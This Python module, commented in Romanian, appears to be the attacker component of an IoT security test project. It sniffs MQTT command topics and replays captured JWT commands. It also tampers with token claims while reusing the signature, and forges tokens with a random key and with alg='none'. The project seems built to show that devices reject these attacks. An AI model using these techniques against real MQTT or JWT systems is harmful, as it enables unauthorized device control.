"""Atacatorul: NU are cheile. Ascultă rețeaua și trimite comenzi falsificate."""

import base64
import json
import secrets
import threading
import time

import jwt

from iotguard.configurare import topic_comanda
from iotguard.mqtt_comun import client_pregatit
from iotguard.tokenuri import DURATA_S, semneaza


# --- Construirea tokenurilor falsificate (funcții pure, ușor de testat) ---

def _b64(date):
    return base64.urlsafe_b64encode(date).rstrip(b"=").decode()


def token_modificat(token, destinatar, actiune):
    """Schimbă destinatarul și acțiunea, dar păstrează semnătura originală."""
    antet, continut, semnatura = token.split(".")
    date = json.loads(base64.urlsafe_b64decode(continut + "=="))
    date["aud"], date["act"] = destinatar, actiune
    return f"{antet}.{_b64(json.dumps(date).encode())}.{semnatura}"


def token_cheie_gresita(destinatar, actiune):
    """Token corect ca formă, dar semnat cu o cheie inventată de atacator."""
    return semneaza(secrets.token_bytes(32), destinatar, actiune)


def token_alg_none(destinatar, actiune):
    """Token „nesemnat” care pretinde în antet că nu are nevoie de semnătură."""
    acum = int(time.time())
    return jwt.encode({"aud": destinatar, "act": actiune, "iat": acum,
                       "exp": acum + DURATA_S, "jti": secrets.token_hex(16)},
                      None, algorithm="none")


# --- Atacatorul din rețea ---

class Atacator:
    def __init__(self, **conexiune):
        self.capturate = {}           # id_dispozitiv -> (token, momentul capturării)
        self._trimise = set()         # ce am trimis noi, ca să nu ne „capturăm” singuri
        self._lacat = threading.Lock()
        self.client = client_pregatit("iotguard-atacator",
                                      abonari=["iotguard/+/comanda"],
                                      la_mesaj=self._intercepteaza, **conexiune)

    def _intercepteaza(self, client, userdata, msg):
        token = msg.payload.decode("utf-8", errors="replace").strip()
        with self._lacat:
            if token not in self._trimise:
                self.capturate[msg.topic.split("/")[1]] = (token, time.time())

    def ultimul_capturat(self, id_dispozitiv):
        with self._lacat:
            return self.capturate.get(id_dispozitiv)

    def _publica(self, id_dispozitiv, token):
        with self._lacat:
            self._trimise.add(token)
        self.client.publish(topic_comanda(id_dispozitiv), token)
        return token

    def reluare(self, id_dispozitiv):
        """Retrimite exact ultima comandă interceptată pentru dispozitiv."""
        capturat = self.ultimul_capturat(id_dispozitiv)
        if capturat is None:
            return None
        return self._publica(id_dispozitiv, capturat[0])

    def modificare(self, sursa, tinta, actiune):
        """Ia o comandă interceptată pentru `sursa` și o redirecționează spre `tinta`."""
        capturat = self.ultimul_capturat(sursa)
        if capturat is None:
            return None
        return self._publica(tinta, token_modificat(capturat[0], tinta, actiune))

    def cheie_gresita(self, id_dispozitiv, actiune):
        return self._publica(id_dispozitiv, token_cheie_gresita(id_dispozitiv, actiune))

    def alg_none(self, id_dispozitiv, actiune):
        return self._publica(id_dispozitiv, token_alg_none(id_dispozitiv, actiune))

    def opreste(self):
        self.client.loop_stop()
        self.client.disconnect()
